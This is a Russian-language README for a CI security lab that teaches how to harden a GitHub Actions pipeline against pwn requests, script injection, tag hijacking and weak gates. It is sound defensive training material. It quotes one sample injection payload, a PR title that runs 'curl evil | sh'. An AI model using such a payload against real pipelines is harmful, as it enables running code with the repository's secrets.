# Lab 09: безопасный CI-пайплайн (GitHub Actions)

**Тема:** собираем всё в один конвейер. Плюс сам CI как цель атаки: у него есть доступ к реджистри, секретам и кластеру.


## Пайплайн из solution/ci.yml

![Пайплайн из solution/ci.yml](../../docs/img/diagram-09-pipeline.png)

Как читать схему: стадии идут слева направо, и каждая — гейт. Если стадия красная, дальше пайплайн
не идёт: образ не соберётся, не запушится и не подпишется. Сначала дешёвые проверки исходников (секреты,
IaC, политики Kyverno), потом сборка и CVE-гейт образа, в конце SBOM, push и keyless-подпись.
Подписывается только то, что прошло все гейты, а кластер (лаба 05) пускает только подписанное.

## Как это работает
- **CI — привилегированная система**: у него есть права на registry, секреты и часто на кластер.
  Взлом CI = подписанный «доверенный» вредонос в проде. Поэтому сам `ci.yml` проверяется не меньше кода.
- **`pull_request_target`** запускается в контексте базового репо, с секретами и write-токеном. Если
  в нём сделать checkout кода из PR, любой форк выполнит свой код с твоими секретами («pwn request»).
- **Script injection.** `${{ ... }}` подставляется в shell **до** запуска. Заголовок PR вида
  `"; curl evil | sh; "` становится кодом. Лечится передачей через `env:` и использованием `"$VAR"`.
- **Pinning по SHA.** Тег action — изменяемая ссылка. В марте 2025 теги `tj-actions/changed-files`
  перевесили на вредоносный коммит, и тысячи репо слили секреты в логи. 40-символьный SHA перевесить нельзя.
- **`permissions`.** `GITHUB_TOKEN` по умолчанию может быть с правом записи. На верхнем уровне
  ставим `contents: read`, и только джоба публикации получает `packages: write` и `id-token: write`.
- **Гейт без `exit-code: 1` или с `continue-on-error`** — это отчёт, который никто не читает, а не гейт.

## Задание
`start/ci.yml` - типичный пайплайн из интернета, в нём **минимум 8 дыр**. Почини его, чтобы:

**Сам пайплайн не взломать:**
- никакого `pull_request_target` с checkout кода PR («pwn request»)
- `permissions` минимальные на верхнем уровне, расширять точечно на джобу
- все `uses:` запинены на **полный SHA коммита** (`@<40 hex> # vX.Y.Z`): тег можно перевесить (см. tj-actions/changed-files, 2025)
- никаких `${{ github.event.pull_request.title }}` в `run:`: это script injection
- `GITHUB_TOKEN` вместо личного PAT, `persist-credentials: false`

**Гейты реально что-то гейтят:**
- secret scan, IaC scan (`trivy config`), проверка манифестов Kyverno CLI (`policies/`)
- CVE-скан образа с `exit-code: 1`, без `continue-on-error`
- SBOM (CycloneDX)
- push + **keyless** подпись cosign по digest (`id-token: write`) + attest SBOM
- никаких `:latest`

```powershell
.\verify.ps1 -SkipPipeline    # только аудит ci.yml
.\run-pipeline.ps1            # локальный прогон стадий (Trivy, Kyverno CLI, build, CVE gate, SBOM)
.\verify.ps1                  # аудит + пайплайн на хорошем app/ (должен пройти) и на лабе 01 start (должен упасть)
```

## Бонус: настоящий GitHub
Запушь этот репо на GitHub, положи `solution/ci.yml` в `.github/workflows/ci.yml` и посмотри, как
подпись проверяется уже по identity, а не по ключу:
```bash
cosign verify ghcr.io/<you>/<repo>/app@sha256:... \
  --certificate-identity-regexp 'https://github.com/<you>/<repo>/.*' \
  --certificate-oidc-issuer https://token.actions.githubusercontent.com
```
Ещё бонус: прогони линтер безопасности GitHub Actions [zizmor](https://github.com/zizmorcore/zizmor) по `start/ci.yml`.

## Вопросы
- Почему PR из форка не должен пушить образ и подписывать его?
- Как связать этот пайплайн с лабой 05: Kyverno в кластере пускает только образы, подписанные **этим** workflow?
- Где в цепочке остаётся доверие «на слово»? (base-образ, сам Trivy, раннер GitHub...)


## Как выглядит проверка

Реальный прогон `verify.ps1`: слева `start`, справа `solution`.

![verify.ps1: start vs solution](../../docs/img/term-09-ci-pipeline.png)

Дырявый `ci.yml` проваливает все 15 проверок аудита. Эталон проходит аудит, а локальный прогон стадий (Trivy, Kyverno CLI, build, CVE gate, SBOM) зелёный на хорошем приложении и **падает** на дырявом из лабы 01. Гейт реально гейтит.

Эталон: `solution/ci.yml`.
